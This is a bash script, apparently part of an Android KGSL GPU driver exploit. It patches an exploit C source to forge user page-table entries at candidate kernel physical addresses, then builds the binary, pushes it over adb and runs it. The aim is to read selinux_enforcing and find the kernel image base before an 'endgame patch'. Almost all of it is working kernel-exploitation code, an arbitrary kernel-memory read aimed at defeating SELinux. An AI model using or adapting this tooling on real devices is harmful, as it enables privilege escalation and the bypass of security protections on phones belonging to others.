#!/usr/bin/env bash
# Probe candidate physical bases for the kernel image by reading
# selinux_enforcing through freshly forged user PTEs (one untouched slot each,
# no TLB reuse, each entry disarmed right after the read).
#
#   PA = (symbol_VA - KIMAGE_VADDR) + image_base ; offset 0x1487200
# Expected winner: value 00000001 (SELinux enforcing).
#
# Usage: bash tools/kgsl_multipa.sh
set -u
cd "$(dirname "$0")/.." || exit 1
NDK_BIN=/home/dev/cdda-bb/tc/android-ndk-r19c/toolchains/llvm/prebuilt/linux-x86_64/bin
CC="$NDK_BIN/armv7a-linux-androideabi27-clang"
SRC_IN=tools/kgsl-a64-kread3.c
SRC_OUT=tools/kgsl-a64-multipa.c
BIN=/tmp/kgsl-a64-multipa
CON=/tmp/multipa.console

[ -f "$SRC_IN" ] || { echo "[-] missing $SRC_IN"; exit 1; }

echo "[*] generating $SRC_OUT"
python3 -I - "$SRC_IN" "$SRC_OUT" <<'PY'
import sys
s = open(sys.argv[1]).read()
a_anchor = '    int ec=-1; for(int e=0;e<512;e++){ if(pg[e*2]==0 && pg[e*2+1]==0){ ec=e; break; } }'
b_anchor = '    park_forever("kernel read test done");'
a = s.index(a_anchor)
b = s.index(b_anchor)
new = '''    /* multi-base SELinux probe: one untouched slot per candidate base */
    unsigned long cand_pa[5]={0x8148F200UL,0x81487200UL,0x81507200UL,0x41507200UL,0x41487200UL};
    const char *cand_nm[5]={"base80008000","base80000000","base80080000","base40080000","base40000000"};
    int slots[5], nsl=0;
    for(int e=0;e<512 && nsl<5;e++) if(pg[e*2]==0 && pg[e*2+1]==0) slots[nsl++]=e;
    for(int i=0;i<nsl;i++){
        uint32_t clo=(uint32_t)((cand_pa[i]&0xFFFFF000UL)|(alo&0xFFFu));
        gw32(gpage+(uint64_t)slots[i]*8u, clo, 0xA00u+(uint32_t)i);
        gw32(gpage+(uint64_t)slots[i]*8u+4u, ahi, 0xA10u+(uint32_t)i);
        SETTLE();
        uint32_t v=guarded_rd((unsigned long)(rb+(unsigned long)slots[i]*0x1000+(cand_pa[i]&0xFFFUL)));
        printf("[6] %s pa=%lx slot=%d val=%08x %s\\n",cand_nm[i],cand_pa[i],slots[i],v,(v==1)?"KREAD-OK":"-");
        gw32(gpage+(uint64_t)slots[i]*8u, 0u, 0xA20u+(uint32_t)i);
        gw32(gpage+(uint64_t)slots[i]*8u+4u, 0u, 0xA30u+(uint32_t)i);
        SETTLE();
    }
'''
s = s[:a] + new + s[b:]
open(sys.argv[2], 'w').write(s)
print("multipa generated")
PY
[ $? -eq 0 ] || { echo "[-] generation failed"; exit 1; }

echo "[*] building $BIN"
"$CC" -static -O2 -w -o "$BIN" "$SRC_OUT" || { echo "[-] build failed"; exit 1; }
ls -l "$BIN" || exit 1

echo "[*] wait for device"
adb wait-for-device || { echo "[-] no device"; exit 1; }
adb shell 'i=0; while [ "$(getprop sys.boot_completed)" != 1 ] && [ $i -lt 60 ]; do sleep 2; i=$((i+1)); done; echo booted' || true

echo "[*] reboot for clean KGSL"
adb reboot || true
adb wait-for-device || { echo "[-] device did not return"; exit 1; }
adb shell 'i=0; while [ "$(getprop sys.boot_completed)" != 1 ] && [ $i -lt 60 ]; do sleep 2; i=$((i+1)); done; echo booted2' || true

echo "[*] push + run (foreground)"
adb push "$BIN" /data/local/tmp/ >/dev/null || { echo "[-] push failed"; exit 1; }
: > "$CON"
timeout 30 adb shell "chmod 755 /data/local/tmp/kgsl-a64-multipa; env ALIAS=1 /data/local/tmp/kgsl-a64-multipa" 2>&1 | tee "$CON"

echo
echo "[*] results:"
grep -E "^\[6\]|KREAD|^\[5\] .*(ALIAS|RESTORED)" "$CON" | tail -20
echo
echo "[i] KREAD-OK with val=00000001 identifies the image base; then the endgame patch."
